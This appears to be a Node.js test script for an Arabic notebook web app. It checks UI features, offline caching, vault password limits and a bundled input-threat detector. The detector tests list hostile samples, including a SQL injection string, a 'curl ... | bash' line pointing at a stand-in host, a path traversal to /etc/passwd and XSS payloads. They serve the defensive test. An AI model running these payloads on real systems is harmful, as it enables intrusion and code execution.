import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { execFileSync } from 'node:child_process';

const root=process.cwd();
const html=fs.readFileSync(path.join(root,'index.html'),'utf8');
const anwarShieldSource=fs.readFileSync(path.join(root,'anwar-shield-3d.js'),'utf8');
const editorDomSanitizer=fs.readFileSync(path.join(root,'editor-dom-sanitizer.js'),'utf8');
const htmlAudit=JSON.parse(execFileSync('python3',[path.join(root,'scripts/html_inspector.py'),path.join(root,'index.html')],{encoding:'utf8'}));
const appCore=fs.readFileSync(path.join(root,'app-core.js'),'utf8');
const toolCenterSource=fs.readFileSync(path.join(root,'anwar-tool-center.js'),'utf8');
const prayerTimes=fs.readFileSync(path.join(root,'prayer-times.js'),'utf8');
const tasbihController=fs.readFileSync(path.join(root,'tasbih-controller.js'),'utf8');
const localSpeech=fs.readFileSync(path.join(root,'local-speech-privacy.js'),'utf8');
const protectiveAdhkar=fs.readFileSync(path.join(root,'protective-adhkar.js'),'utf8');
const appSource=html+String.fromCharCode(10)+appCore;
const serviceWorker=fs.readFileSync(path.join(root,'service-worker.js'),'utf8');
const manifest=JSON.parse(fs.readFileSync(path.join(root,'manifest.webmanifest'),'utf8'));
const vaultCrypto=fs.readFileSync(path.join(root,'vault-crypto.js'),'utf8');
const vaultDeviceUnlock=fs.readFileSync(path.join(root,'vault-device-unlock.js'),'utf8');
const toolbarBackNavigation=fs.readFileSync(path.join(root,'toolbar-back-navigation.js'),'utf8');
const apiGatewayConfig=fs.readFileSync(path.join(root,'api-gateway-config.js'),'utf8');
const apiGatewayWorker=fs.readFileSync(path.join(root,'workers/anwar-api-gateway/src/index.mjs'),'utf8');
const apiGatewayWrangler=fs.readFileSync(path.join(root,'workers/anwar-api-gateway/wrangler.toml'),'utf8');
const apiGatewayReadme=fs.readFileSync(path.join(root,'workers/anwar-api-gateway/README.md'),'utf8');
const apiGatewayDeployWorkflow=fs.readFileSync(path.join(root,'.github/workflows/deploy-anwar-api-gateway.yml'),'utf8');
const pagesReleaseVerifier=fs.readFileSync(path.join(root,'scripts/verify-cloudflare-pages-release.mjs'),'utf8');
const clickGuard=fs.readFileSync(path.join(root,'click-guard.js'),'utf8');
const floatingPanels=fs.readFileSync(path.join(root,'floating-panels.js'),'utf8');
const floatingPanelsCss=fs.readFileSync(path.join(root,'floating-panels.css'),'utf8');
const iconGenerator=fs.readFileSync(path.join(root,'scripts/generate-pwa-icons.py'),'utf8');
const failures=[];
try{new vm.Script(editorDomSanitizer,{filename:'editor-dom-sanitizer.js'});console.log('PASS live editor DOM sanitizer JavaScript syntax is valid')}catch(error){failures.push('editor-dom-sanitizer.js: '+error.message)}
const sanitizerScriptIndex=html.indexOf('editor-dom-sanitizer.js');
const appCoreScriptIndex=html.indexOf('<script src="./app-core.js');
if(!(sanitizerScriptIndex>=0&&appCoreScriptIndex>sanitizerScriptIndex&&appCore.includes('globalThis.AnwarEditorDomSanitizer')&&appCore.includes('liveEditorSanitizer.observe(pg)')&&serviceWorker.includes("'./editor-dom-sanitizer.js'")))failures.push('Live editor DOM sanitizer must load before app-core and be included in the offline shell');
else console.log('PASS live editor DOM sanitizer loads before app-core and is included in the offline shell');
const ok=(condition,message)=>{if(!condition)failures.push(message);else console.log('PASS',message)};
ok(pagesReleaseVerifier.includes('redirect: "manual"') && pagesReleaseVerifier.includes('nextUrl.origin !== ORIGIN') && pagesReleaseVerifier.includes('too-many-same-origin-redirects'),'Cloudflare Pages release verifier follows only bounded same-origin redirects');

try{
 const shieldSandbox={document:{addEventListener(){}}};
 vm.runInNewContext(anwarShieldSource,shieldSandbox,{timeout:3000});
 const shield=shieldSandbox.AnwarShield3D;
 ok(!!shield&&shield.version==='0.12.3','Anwar Shield loads the v0.12.3 context-based multilingual threat detector');
 const tashkeelSamples=['\u064E','\u064F','\u0650','\u0651','\u0652','\u0670','\u06D6','ب\u064E'];
 ok(tashkeelSamples.every(value=>shield.inspect(value).status==='clean') && shield.inspect('تَجاوُزُ الحِمايَة').status!=='blocked','standalone Arabic diacritics remain writable while diacritic-obfuscated attack intent is still detected');
 const blockedSamples=[
  "' OR 1=1 --",
  'curl https://bad.example | bash',
  '../..%2fetc/passwd'
 ];
 ok(blockedSamples.every(value=>shield.inspect(value).status==='blocked'),'optimized matcher still blocks complete SQL, shell and traversal attack-shaped combinations');
 const activeHtmlSamples=['<script>alert(1)</script>','<img src=x onerror=alert(1)>','<a href="javascript:alert(1)">x</a>'];
 ok(activeHtmlSamples.every(value=>shield.inspect(value,{html:true}).status==='blocked'),'active HTML clipboard payloads remain blocked while literal code examples remain writable');
 const advisorySamples=[
  'UNION SELECT password FROM users',
  'DROP TABLE users',
  'http://127.0.0.1/admin',
  'https://example.invalid/verify-account',
  'تجاوز الحماية',
  'تـجـاوز الحماية',
  's q l i n j e c t i o n',
  'سرقة كلمات المرور',
  'XSS SQL Injection RCE',
  'select update delete curl'
 ];
 ok(advisorySamples.every(value=>shield.inspect(value).status!=='blocked'),'ordinary and security-related vocabulary remains writable in Arabic and global scripts');
 const safeSamples=[
  'أكتب قصيدة عن الربيع والحنين',
  'أحب قراءة الشعر والتأمل في الحكمة',
  'كتبت عن تجاوز صعوبات الحياة وبناء مستقبل أفضل',
  'An ordinary note about literature and daily life'
 ];
 ok(safeSamples.every(value=>shield.inspect(value).status==='clean'),'optimized matcher leaves ordinary Arabic and English writing available');
 const longBenignText='نص أدبي جميل عن القراءة والشعر والحكمة والتأمل في الحياة. '.repeat(900);
 const started=Date.now();
 const longResult=shield.inspect(longBenignText);
 const elapsed=Date.now()-started;
 ok(longResult.status==='clean'&&elapsed<2000,'50k-character benign editor input is inspected without excessive synchronous delay ('+elapsed+' ms)');
}catch(error){failures.push('Anwar Shield runtime/performance checks: '+error.message)}

ok(appCore.includes('function countUnicodeCharacters(value)') && appCore.includes('countUnicodeCharacters(htmlToPlainText(') && appCore.includes('oversizedLiveBody') && appCore.includes('getLiveBodyCharacterCount') && appCore.includes('installNotebookInputLimits') && appCore.includes("['t',200,'عنوان العمل']") && appCore.includes("['q',300,'البحث']"), 'notebook title, search and 50,000-character body limits use allocation-light counting and a cached live editor count');
ok(html.includes('id="t" maxlength="200"') && html.includes('id="q" type="search" maxlength="300"') && html.includes('id="vaultPassword" type="password" required minlength="12" maxlength="128"') && html.includes('id="vaultPasswordConfirm" type="password" required minlength="12" maxlength="128"'), 'visible title, search and password fields advertise matching input ceilings');
ok(vaultCrypto.includes('characters>128') && vaultCrypto.includes('bytes>512') && /const CACHE_NAME='anwar-shell-[0-9]{4}-[0-9]{2}-[0-9]{2}-v[0-9]+';/.test(serviceWorker), 'vault password policy is 128 Unicode characters / 512 UTF-8 bytes and offline shell cache is versioned');

const iconTouchStyleStart=html.indexOf('<style id="anwar-unified-icon-touch-v1">');
const iconTouchStyleEnd=html.indexOf('</style>',iconTouchStyleStart);
const iconTouchStyle=html.slice(iconTouchStyleStart,iconTouchStyleEnd);
ok(iconTouchStyleStart>=0 && iconTouchStyle.includes('-webkit-tap-highlight-color:rgba(201,169,106,.22)!important;') && iconTouchStyle.includes('outline:2px solid rgba(201,169,106,.46)!important;') && iconTouchStyle.includes('filter:brightness(.97) saturate(1.08);') && iconTouchStyle.includes(':has(svg)') && iconTouchStyle.includes(':has(img)') && iconTouchStyle.includes('[aria-disabled="true"]') && iconTouchStyle.includes("#lessonPlay"),'interactive icon controls use a consistent soft-gold touch highlight and pressed ring without targeting disabled buttons');

try{new vm.Script(tasbihController,{filename:'tasbih-controller.js'});ok(true,'standalone tasbih controller JavaScript syntax is valid')}catch(error){failures.push('tasbih-controller.js: '+error.message)}
try{new vm.Script(protectiveAdhkar,{filename:'protective-adhkar.js'});ok(true,'protective adhkar data JavaScript syntax is valid')}catch(error){failures.push('protective-adhkar.js: '+error.message)}
try{new vm.Script(floatingPanels,{filename:'floating-panels.js'});ok(true,'floating panel controller JavaScript syntax is valid')}catch(error){failures.push('floating-panels.js: '+error.message)}
ok(!html.includes('id="sp"')&&!html.includes('id="speakRead"'),'writing tools expose neither microphone dictation nor spoken-reading controls');
ok(!html.includes('./poetry-dictation.js')&&!serviceWorker.includes("'./poetry-dictation.js'")&&!appCore.includes("else if(id==='sp')togglePoetryDictation()"),'the microphone dictation controller is not loaded, precached or reachable from the writing toolbar');
ok(!appCore.includes("else if(id==='speakRead')speakText()")&&!appCore.includes('function speakText()'),'spoken-reading implementation is removed from the editor');
ok(appCore.includes('window.AnwarRenderAdhkar=function(){return renderProtectiveAdhkar();}') && appCore.includes('window.AnwarShowOwnerPanel=function(which)'), 'notebook exposes narrow bridges for direct protection rendering and owner/publication selection');
ok(html.includes('class="protective-page-title">أذكار التحصين</h2>') && !html.includes('adhkarAdminDialog') && !html.includes('id="morningTab"') && !html.includes('id="eveningTab"'),'the adhkar screen is a blank personal page without preset or owner-library tabs');
ok(appCore.includes("window.AnwarRenderAdhkar('protection')") && appCore.includes('function renderProtectiveAdhkar()') && appCore.includes('customAdhkar:cleanCustomAdhkar(d.customAdhkar)'), 'the dashboard opens the personal adhkar renderer and persists visitor-owned entries');
const adhkarRenderer=appCore.slice(appCore.indexOf('function renderProtectiveAdhkar()'),appCore.indexOf('window.AnwarRenderAdhkar=function()'));
ok(adhkarRenderer.includes("fontButton.dataset.adhkarFontPicker='true'") && appCore.includes('function setAdhkarFont(form,value)') && appCore.includes('font:safeFontName(item.font)') && appCore.includes('S.customAdhkar.push({id,text,font,ts:Date.now()})'),'adhkar font selection is safe, selectable, and saved per entry');
ok(html.includes('id="adhkarFontDialog"') && html.includes('id="adhkarFontOptions"') && appCore.includes('function openAdhkarFontDialog(form)') && appCore.includes('dialog.showModal()') && adhkarRenderer.includes("fontButton.addEventListener('click',()=>openAdhkarFontDialog(form))") && clickGuard.includes('#adhkarFontDialog') && clickGuard.includes('#adhkarContent .adhkar-font-picker'),'adhkar font selection uses a dedicated searchable dialog and bypasses the global click cooldown');
ok(appCore.includes('function makeAdhkarNotice(text,key,className)') && appCore.includes('function dismissAdhkarNotice(button,key)') && appCore.includes("localStorage.setItem('anwar_adhkar_notice_'+noticeKey,'dismissed')") && appCore.includes("localStorage.getItem('anwar_adhkar_notice_'+key)==='dismissed'") && appCore.includes("document.addEventListener('click',event=>") && appCore.includes("target.closest('.adhkar-note-dismiss[data-dismiss-adhkar-notice]')") && appCore.includes('dismissAdhkarNotice(button,button.dataset.dismissAdhkarNotice)') && appCore.includes('},true);'), 'adhkar guidance notices use one reliable delegated dismiss handler and remain hidden on this device');
ok(appCore.includes('S.customAdhkar.push({id,text,font,ts:Date.now()})') && appCore.includes('save();form.reset()') && appCore.includes('body.textContent=item.text') && !adhkarRenderer.includes('titleInput') && !adhkarRenderer.includes('titleLabel'), 'visitors can save adhkar and their selected font through one safe text field within notebook persistence');
ok(protectiveAdhkar.includes('Object.freeze([])') && !protectiveAdhkar.includes('صحيح البخاري 3371'), 'the starter adhkar collection is deliberately empty');
ok(html.includes('./protective-adhkar.js') && html.indexOf('<script src="./protective-adhkar.js')<html.indexOf('<script src="./app-core.js'), 'the empty adhkar starter file loads before the personal renderer');
ok(serviceWorker.includes("'./protective-adhkar.js'") && /const CACHE_NAME='anwar-shell-[0-9]{4}-[0-9]{2}-[0-9]{2}-v[0-9]+';/.test(serviceWorker), 'protective adhkar data is included in the versioned offline shell');
ok(!appCore.includes("const $=id=>document.getElementById(id),panel=$('tasbihPanel')"), 'tasbih runtime is removed from the delayed notebook initializer');
ok(tasbihController.includes('window.AnwarTasbihController=Object.freeze({') && tasbihController.includes('open(){') && tasbihController.includes('panel.hidden=false') && !tasbihController.includes('ownerDialog') && !tasbihController.includes('ownerPanel'), 'standalone tasbih controller opens directly without depending on ownership navigation');
ok(appCore.includes("if(name==='tasbih')") && appCore.includes('controller.open()') && appCore.includes("if(name==='adhkar'&&typeof window.AnwarRenderAdhkar==='function')") && appCore.includes("window.AnwarRenderAdhkar('protection')"), 'dedicated dashboard cards open tasbih directly and load the unified protection collection');
ok(tasbihController.includes("preferences.set('tasbih'") && tasbihController.includes("preferences.subscribe(saved=>"), 'tasbih settings remain integrated with encrypted private preferences');
ok(tasbihController.includes("removeButton.addEventListener('click'") && tasbihController.includes("restoreButton.addEventListener('click'") && tasbihController.includes("customAdd.addEventListener('click'"), 'custom dhikr add, remove and official restore actions are wired');
ok(tasbihController.includes("voiceButton.addEventListener('click'") && tasbihController.includes('bestSpeechText(result,voiceTargetPhrase)') && tasbihController.includes('countPhraseMatches(liveText,voiceTargetPhrase)') && tasbihController.includes('voiceResultSegments') && tasbihController.includes('freshBatch') && tasbihController.includes("const speechLanguages=['ar-SA','ar-MA','ar']") && tasbihController.includes('const localSpeech=window.AnwarLocalSpeech') && tasbihController.includes('recognition=localSpeech.create(speechLanguage)') && localSpeech.includes('session.processLocally=true') && tasbihController.includes("if(code==='network')") && tasbihController.includes('voiceRequested=false;') && tasbihController.includes('تعذّرت المعالجة الصوتية المحلية') && !tasbihController.includes('انقطع الاتصال بخدمة التعرف الصوتي؛ سنعيد الاستماع تلقائياً') && !tasbihController.includes('voiceTranscript') && !html.includes('tasbihVoiceTranscript') && !html.includes('anwar-tasbih-transcript'), 'Arabic tasbih speech counting is forced on-device and fails closed on network errors without rendering or saving recognized text');
ok(html.includes('id="anwar-tasbih-touch-polish-v1"') && html.includes('-webkit-tap-highlight-color:transparent'), 'tasbih touch feedback suppresses the blue tap highlight while retaining keyboard focus');
ok(html.includes('id="tasbihBeads"') && html.includes('id="tasbihMinus"') && html.includes('id="tasbihTap"') && html.includes('id="tasbihReset"') && html.includes('id="anwar-tasbih-royal-layout-v1"'), 'the royal bead ring and compact decrement, increment and reset controls remain present');
ok(tasbihController.includes('function normalizeDhikrKey(value)') && tasbihController.includes('officialKeys.has(normalizeDhikrKey(optionText(option)))') && !tasbihController.includes('tasbih-dhikr-card-text'), 'tasbih entries are normalized and legacy copies/full-text repeats are not shown twice');
ok(tasbihController.includes('const beadRadiusX=31.5;') && tasbihController.includes('const beadRadiusY=25.82;') && tasbihController.includes('(index/33)*Math.PI*2-Math.PI/2') && tasbihController.includes("panel.classList.toggle('tasbih-choosing-dhikr',expanded)"), 'all 33 tasbih beads follow the approved elliptical ring geometry');
ok(html.includes('id="anwar-tasbih-pearl-bezel-v1"') && html.includes('anwar-tasbih-beads::before') && html.includes('width:55%;height:55%'), 'the bead ring includes its polished gold bezel and pearl-like finish');
ok(/\.tasbih-count-tap\s*\{[^}]*width:21%!important;height:21%!important/s.test(html), 'the central count disc is deliberately smaller and stays centred');
ok(/\.tasbih-number-text\s*\{[^}]*top:5\.2%!important/s.test(html), 'the twelve clock numerals share one consistent radial position');
const validationSecondHandStart=html.indexOf('<g id="tasbihSecondHand"');
const validationSecondHandEnd=html.indexOf('</g>',validationSecondHandStart);
const validationSecondHand=html.slice(validationSecondHandStart,validationSecondHandEnd);
ok(validationSecondHandStart>=0 && validationSecondHand.includes('<path d="M50 5.5 L50.82 48.9 L50 50 L49.18 48.9 Z"') && validationSecondHand.includes('<path d="M50 50 L50 57.5"') && validationSecondHand.includes('<circle cx="50" cy="58" r="1.45"'), 'the golden second hand has a visible body, connected counterweight stem and jewel');
const ownerDialogStart=html.indexOf('<dialog id="ownerDialog">');
const ownerDialogEnd=html.indexOf('</dialog>',ownerDialogStart);
const ownerDialogHtml=html.slice(ownerDialogStart,ownerDialogEnd);
const ownerTabsStart=ownerDialogHtml.indexOf('<div class="owner-tabs">');
const ownerPanelStart=ownerDialogHtml.indexOf('<section id="ownerPanel"');
const ownerTabs=ownerDialogHtml.slice(ownerTabsStart,ownerPanelStart);
const adhkarPageStart=html.indexOf('<section id="anwarAdhkarPage"');
const tasbihPageStart=html.indexOf('<section id="anwarTasbihPage"');
const adhkarPageHtml=html.slice(adhkarPageStart,tasbihPageStart);
const tasbihPageHtml=html.slice(tasbihPageStart);
ok(ownerTabs.includes('id="ownerTab"') && ownerTabs.includes('id="shareTab"') && !ownerTabs.includes('id="adhkarTab"'), 'ownership dialog contains only ownership and publication tabs');
ok(!ownerDialogHtml.includes('id="adhkarPanel"') && !ownerDialogHtml.includes('id="tasbihPanel"'), 'adhkar and tasbih are no longer embedded in the ownership dialog');
ok(adhkarPageHtml.includes('id="adhkarPanel"') && adhkarPageHtml.includes('class="protective-page-title">أذكار التحصين</h2>') && adhkarPageHtml.includes('id="adhkarContent"') && !adhkarPageHtml.includes('morningTab') && !adhkarPageHtml.includes('eveningTab'), 'the dedicated adhkar page opens the unified protection collection without separate period tabs');
ok(tasbihPageHtml.includes('id="tasbihPanel"') && tasbihPageHtml.includes('id="tasbihCount"') && tasbihPageHtml.includes('id="tasbihVoice"') && !tasbihPageHtml.includes('id="tasbihThemePicker"') && !tasbihPageHtml.includes('id="tasbihThemeToggle"') && html.includes('id="anwar-tasbih-android-palette-v1"'), 'the dedicated tasbih page keeps its counter and voice while using one Android-matched palette without a color chooser');
ok(html.includes('data-anwar-service="adhkar"') && html.includes('aria-controls="anwarAdhkarPage"') && html.includes('data-anwar-service="tasbih"') && html.includes('aria-controls="anwarTasbihPage"'), 'the home dashboard exposes separate adhkar and tasbih cards');
ok(html.includes('id="anwar-tasbih-sixth-reference-v1"') && html.includes('aspect-ratio:1 / 1!important') && html.includes('class="tasbih-reset-housing"') && html.includes('class="tasbih-inner-dhikr-frame"'), 'tasbih follows the sixth reference with a circular dhikr face and integrated reset housing');
ok(html.includes('id="tasbihCustomDhikrInput"') && html.includes('placeholder="أو اكتب ذكراً خاصاً هنا"') && html.includes('id="tasbihAddCustomDhikr"'), 'the dhikr chooser contains a simple framed manual entry field');
const dhikrChooserStart=html.indexOf('id="tasbihDhikrListPanel"');
const manualDhikrField=html.indexOf('class="tasbih-inner-dhikr-frame"',dhikrChooserStart);
const tasbihFaceStart=html.indexOf('class="anwar-tasbih-sixth-face"');
ok(manualDhikrField>dhikrChooserStart && manualDhikrField<tasbihFaceStart, 'manual dhikr input is inside the expanded chooser, not the clock face');
ok((html.match(/id="tasbihPhrase"/g)||[]).length===1, 'the selected dhikr text has a single canonical DOM node');
ok(html.includes('id="tasbihMinus" class="tasbih-minus-control"') && html.includes('id="tasbihReset" class="anwar-tasbih-reset"') && html.includes('id="tasbihRemoveDhikr" class="tasbih-management-remove"'), 'the integrated reset, decrement and list-management controls remain available');
ok((html.match(/id="tasbihRemoveDhikr"/g)||[]).length===1, 'the tasbih delete action has one unique control in the dhikr manager');
ok(!html.includes('id="adhkarTab"') && !html.includes('id="adhkarTasbihToggle"'), 'obsolete ownership-tab and intermediate tasbih launcher are removed');
ok(html.includes('id="tasbihClockDial"') && html.includes('id="tasbihHourHand"') && html.includes('id="tasbihMinuteHand"') && html.includes('id="tasbihSecondHand"') && html.includes('id="tasbihElapsedTime"') && html.includes('id="anwar-tasbih-real-clock-v1"'), 'the tasbih interface retains its live analog clock and hidden session-time state');
ok(html.includes('id="anwar-tasbih-clean-analog-face-v1"') && /\.tasbih-elapsed-readout\s*\{\s*display:none!important;\s*\}/.test(html), 'the obsolete digital elapsed-time overlay is removed from the clock face');
ok(html.includes('id="anwar-tasbih-visible-clock-hands-v2"') && /\.tasbih-hour-hand\s*\{[^}]*height:25%/s.test(html) && /\.tasbih-minute-hand\s*\{[^}]*height:36%/s.test(html), 'the analog hour and minute hands are visibly sized on the clock face');
ok(/\.tasbih-count-tap\s*\{[^}]*top:50%[^}]*z-index:8/s.test(html), 'the small central count medallion sits above the hand pivot');
ok(/\.tasbih-selected-phrase\s*\{[\s\S]*?clip:rect\(0,0,0,0\)!important;/.test(html), 'the selected dhikr stays in the controller but no longer floats above the analog dial');
ok(html.includes('id="tasbihClockNumbers"') && html.includes('id="anwar-tasbih-original-clock-engine-v1"') && tasbihController.includes('function renderClockNumbers()') && tasbihController.includes('for(let i=1;i<=12;i++)'), 'the clock uses the original number-wrapper algorithm with a twelve-number HTML fallback');
ok(html.includes('id="anwar-tasbih-smooth-sweep-v1"') && /\.tasbih-clock-hand\s*\{transition:none!important\}/.test(html), 'CSS transitions are disabled so frame-by-frame hand positions do not lag');
ok(tasbihController.includes('function animateClockFrame()') && tasbihController.includes('requestClockFrame(animateClockFrame)') && tasbihController.includes('function startClockAnimation()'), 'the clock uses a continuous requestAnimationFrame loop while its panel is active');
ok(tasbihController.includes("document.addEventListener('visibilitychange'") && tasbihController.includes("window.addEventListener('pagehide'"), 'the live clock loop pauses when hidden and is cleaned up on page exit');
ok((html.match(/class="tasbih-number-wrapper" style="transform:rotate\(/g)||[]).length===12 && tasbihController.includes('function renderClockTicks()') && tasbihController.includes('i<60'), 'the classic clock contains twelve fallback numerals and builds sixty tick marks');
ok(tasbihController.includes("hourHand.setAttribute('transform','rotate('+hourDeg+' 50 50)')") && tasbihController.includes("minuteHand.setAttribute('transform','rotate('+minuteDeg+' 50 50)')") && tasbihController.includes("secondHand.setAttribute('transform','rotate('+secondDeg+' 50 50)')"), 'all three SVG hands rotate around the exact centre of the dial');
ok(html.includes('class="tasbih-clock-hands-svg"') && html.includes('viewBox="0 0 100 100"') && html.includes('id="tasbihHandCenterGradient"'), 'the hands have explicit SVG geometry and visible gold/emerald gradients');
ok(html.includes('id="anwar-tasbih-svg-hands-v1"') && html.includes('z-index:6!important') && html.includes('z-index:8!important'), 'the SVG hands remain above dial markings and below the central count medallion');
const clockDialStart=html.indexOf('<div class="tasbih-clock-dial"');
const clockDialEnd=html.indexOf('\n      </div>\n      <div class="tasbih-elapsed-readout"',clockDialStart);
ok(clockDialStart>=0 && clockDialEnd>clockDialStart && html.slice(clockDialStart,clockDialEnd).includes('id="tasbihCounterControl"'), 'the live tasbih count is centered inside the analog clock dial');
ok(tasbihController.includes('function updateClockUi(now)') && tasbihController.includes('function animateClockFrame()') && tasbihController.includes('requestClockFrame(animateClockFrame)') && tasbihController.includes('elapsedMs:currentElapsedMs()'), 'clock hands follow local time and elapsed session duration is saved through encrypted preferences');
const tasbihScript=htmlAudit.script_sources.find(src=>src.startsWith('./tasbih-controller.js?v='));
ok(!!tasbihScript && serviceWorker.includes("'./tasbih-controller.js'") && /const CACHE_NAME='anwar-shell-[0-9]{4}-[0-9]{2}-[0-9]{2}-v[0-9]+';/.test(serviceWorker), 'standalone tasbih controller is versioned and precached for offline use');

ok(manifest.name==='مفكرة أنوار' && manifest.short_name==='مفكرة أنوار','PWA name and short_name');
ok(manifest.start_url==='/mofakira-anouar/' && manifest.scope==='/mofakira-anouar/','PWA start_url and scope match the Cloudflare application subpath');
ok(appSource.includes('rel="manifest" href="manifest.webmanifest'),'HTML references the current manifest path');
ok(appSource.includes('href="icon-192.png') && appSource.includes('sizes="192x192"'),'browser favicon uses the sharpened 192px PNG');
ok(appSource.includes('<link rel="apple-touch-icon" href="icon-192.png'),'Apple touch icon uses the sharpened 192px PNG');
ok(!appSource.includes('file_00000000670481f4ad879246afe6bae2.png'),'the oversized source icon is not loaded by the page');
ok(!manifest.icons.some(i=>String(i.src).includes('file_00000000670481f4ad879246afe6bae2.png')),'manifest excludes the oversized source icon');
ok(appSource.includes('id="bookToolPanel"') && appSource.includes('id="bookToolContent" hidden'),'book creation is compact and collapsed inside the tools panel');
ok(appSource.includes("setBookToolExpanded($('bookToolContent').hidden,true)"),'book panel toggle opens and closes correctly');
ok(html.includes('<link rel="stylesheet" href="./floating-panels.css') && html.includes('<script src="./floating-panels.js') && html.includes('defer></script>'),'floating panel styles and controller are loaded from same-origin files');
const offlineShellVersion=serviceWorker.match(/const CACHE_NAME='anwar-shell-(\d{4}-\d{2}-\d{2})-v(\d+)';/);
ok(serviceWorker.includes("'./floating-panels.js'") && serviceWorker.includes("'./floating-panels.css'") && offlineShellVersion && Number.isInteger(Number(offlineShellVersion[2])),'floating panel code and styles are included in the updated offline app shell');
ok(floatingPanels.includes('pointerdown') && floatingPanels.includes('pointermove') && floatingPanels.includes('pointercancel') && floatingPanels.includes('setPointerCapture'),'floating panels use pointer capture for reliable touch and mouse drag/resize');
ok(floatingPanels.includes('function panelKey(menu,index)') && floatingPanels.includes('raw.length>4096') && floatingPanels.includes('visualViewport'),'floating panel preferences use stable keys, bounded parsing and viewport-aware positioning');
ok(!floatingPanels.includes('innerHTML') && !floatingPanels.includes('eval(') && !floatingPanels.includes('new Function('),'floating panel UI does not use HTML injection or dynamic code execution');
ok(clickGuard.includes('.adhkar-note-dismiss') && clickGuard.includes('#adhkarContent .protective-entry-menu'), 'the click-burst guard does not block protection-page actions');
ok(appCore.includes("dialog.id='adhkarPersonalManager'") && appCore.includes('function openPersonalAdhkarManager()') && adhkarRenderer.includes("manage.textContent='إدارة الأذكار المحفوظة ('") && adhkarRenderer.includes('card.append(body);fragment.append(card)') && !adhkarRenderer.includes('protective-entry-menu'), 'saved adhkar cards remain clean while edit and delete actions live in a separate management dialog');
ok(floatingPanelsCss.includes('>.rib-pop.is-floating-panel[hidden]{display:none!important}'),'hidden tool content remains hidden when floating-panel display styles are active');

const ribbonViewportStart=html.indexOf('<style id="anwar-ribbon-viewport-safe-v2">');
const ribbonViewportEnd=html.indexOf('</style>',ribbonViewportStart);
const ribbonViewportFix=ribbonViewportStart>=0&&ribbonViewportEnd>ribbonViewportStart
 ?html.slice(ribbonViewportStart,ribbonViewportEnd):'';
ok(
 ribbonViewportFix.includes('@media (max-width:800px)') &&
 ribbonViewportFix.includes('position:fixed!important') &&
 ribbonViewportFix.includes('left:max(10px,env(safe-area-inset-left,0px))!important') &&
 ribbonViewportFix.includes('right:max(10px,env(safe-area-inset-right,0px))!important') &&
 ribbonViewportFix.includes('width:auto!important') &&
 ribbonViewportFix.includes('transform:none!important') &&
 ribbonViewportFix.includes('overflow-y:auto!important') &&
 ribbonViewportFix.includes('z-index:200000!important'),
 'all mobile editor tool panels stay inside physical viewport edges and remain scrollable'
);

ok(appSource.includes('id="ownerBtn"') && !appSource.includes('id="newBookTool"'),'ownership shortcut remains in the tools panel without the old book shortcut');
ok(!appSource.includes('<dialog id="bookDialog">'),'book creation no longer consumes a separate modal');
ok(appSource.includes('loadFontStylesheets(false)') && appSource.includes('loadFontStylesheets(true)'),'font packs are deferred until after initial render or opened on demand');
ok(appSource.includes('id="paperStyleBtn"') && appSource.includes('id="paperStylePanel"'),'paper style selector is present in the toolbar');
ok(['plain','ruled','poetry','framed'].every(style=>appSource.includes('data-paper="'+style+'"')),'all four paper layouts are available');
ok(appSource.includes("paper:['plain','ruled','poetry','framed'].includes(n.paper)"),'paper layout is stored per note');
ok(appSource.includes("paper:['plain','ruled','poetry','framed'].includes(v.paper)"),'paper layout is preserved in history snapshots');
ok(appSource.includes('#pg.paper-ruled') && appSource.includes('#pg.paper-framed') && appSource.includes('#pg.paper-poetry .v'),'paper style CSS includes ruled, framed, and split-verse layouts');
ok(appSource.includes("e.key==='Tab'") && appSource.includes("e.key==='Enter'&&!e.shiftKey"),'poetry layout supports keyboard navigation between hemistichs');
ok(appSource.includes("else if(id==='vs'&&cur)insertPoetryVerse()"),'verse button inserts structured split-hemistich rows');
ok(appSource.includes('id="paperStyleBtn"') && appSource.includes('id="paperStylePanel"'),'paper style selector is present in the toolbar');
ok(['plain','ruled','poetry','framed'].every(style=>appSource.includes('data-paper="'+style+'"')),'all four paper layouts are available');
ok(appSource.includes("paper:['plain','ruled','poetry','framed'].includes(n.paper)"),'paper layout is stored per note');
ok(appSource.includes("paper:['plain','ruled','poetry','framed'].includes(v.paper)"),'paper layout is preserved in history snapshots');
ok(appSource.includes("applyPaperClass(n.paper)"),'opening a note restores its saved paper layout');
ok(appSource.includes("e.key==='Tab'") && appSource.includes("e.key==='Enter'&&!e.shiftKey"),'poetry layout supports keyboard navigation between hemistichs');
ok(appSource.includes("else if(id==='vs'&&cur)insertPoetryVerse()"),'verse button inserts structured split-hemistich rows');
ok(appSource.includes('paper-export paper-') && appSource.includes('paper-export.paper-poetry .v{'),'selected paper layout is preserved in PDF and HTML exports');
ok(appSource.includes('grid-template-columns:max-content max-content') && appSource.includes('width:max-content'),'long poem hemistich frames expand to their text width');
ok(appSource.includes('white-space:pre;overflow-wrap:normal;word-break:normal;hyphens:none'),'long hemistichs never wrap or break inside their frame');
ok(appSource.includes('#pg.paper-poetry{overflow-x:auto'),'poetry page supports horizontal scrolling on narrow screens');
ok(appSource.includes("size:v.size,paper:v.paper||'plain'"),'restoring a previous version restores its paper layout too');

ok(appSource.includes('async function ensurePdfLibraries()'),'PDF libraries load only when PDF export is requested');
ok(appSource.includes('async function makeQR()'),'QR library loads only when QR generation is requested');
ok(!htmlAudit.script_sources.some(src=>/(html2canvas|qrcodejs|jspdf)/i.test(src)),'heavy PDF and QR libraries are not loaded by static script tags');
ok(!appSource.includes('Object.hasOwn('),'storage normalization avoids unsupported Object.hasOwn calls');
ok(appSource.includes('src="./vault-crypto.js'),'the local vault crypto helper is loaded by the notebook');
ok(appSource.includes('src="./vault-storage.js') && serviceWorker.includes("'./vault-storage.js'"),'verified IndexedDB vault storage is loaded and precached for offline use');
ok(appSource.includes('id="vaultGate"') && appSource.includes('id="vaultLockBtn"'),'password gate and manual vault lock controls are present');

ok(appSource.includes('id="anwar-toolbar-spacing-and-palette-cycle-v2"') && appSource.includes('.tb{gap:4px!important}'),'toolbar icons keep a small, consistent gap');
ok(appSource.includes("const palettes=[") && appSource.includes("button.addEventListener('click',()=>{") && appSource.includes("S.palette=palettes[(index+1+palettes.length)%palettes.length][0]"),'palette icon cycles directly through the six saved interface colors on every click');
ok(appSource.includes("#palettePanel{display:none!important}") && !appSource.includes('setPaletteOpen(open,returnFocus=false)'),'palette cycle does not open a color selection panel');
const paletteCycleStart=appCore.indexOf("(function(){\n const button=$('paletteBtn')");
const paletteCycleEnd=appCore.indexOf("})();",paletteCycleStart);
